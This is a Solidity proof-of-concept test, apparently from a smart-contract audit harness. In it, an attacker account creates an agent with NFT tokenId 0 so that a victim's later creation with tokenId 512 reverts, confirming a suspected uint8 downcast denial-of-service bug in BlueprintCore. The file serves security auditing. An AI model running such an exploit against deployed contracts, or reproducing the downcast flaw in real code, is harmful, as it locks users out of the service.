// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../src/BlueprintCore.sol";

contract Exploit_9105_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xA77AC);
        address victim1 = address(0x1111);
        address victim2 = address(0x2222);

        _attacker(attacker);
        _victim(victim1);
        _victim(victim2);

        nft.mint(attacker, 0);
        nft.mint(victim1, 256);
        nft.mint(victim2, 512);

        // Probe 1: victim1 creates agent with tokenId 256 (legitimate, must succeed)
        vm.prank(victim1);
        (bool okBefore, ) = _probe(
            "highTokenIdCreate",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createAgentWithNFT,
                (bytes32(uint256(1)), "proposal", address(0), "url", 256)
            )
        );
        assertTrue(okBefore, "probe before failed");

        // Attack: attacker fills low slot 0
        vm.prank(attacker);
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposal", address(0), "url", 0);

        // Probe 2: victim2 creates agent with tokenId 512 (must revert if downcast bug exists)
        vm.prank(victim2);
        (bool okAfter, ) = _probe(
            "highTokenIdCreate",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createAgentWithNFT,
                (bytes32(uint256(3)), "proposal", address(0), "url", 512)
            )
        );
        assertFalse(okAfter, "DoS not achieved - no uint8 downcast bug");
    }
}
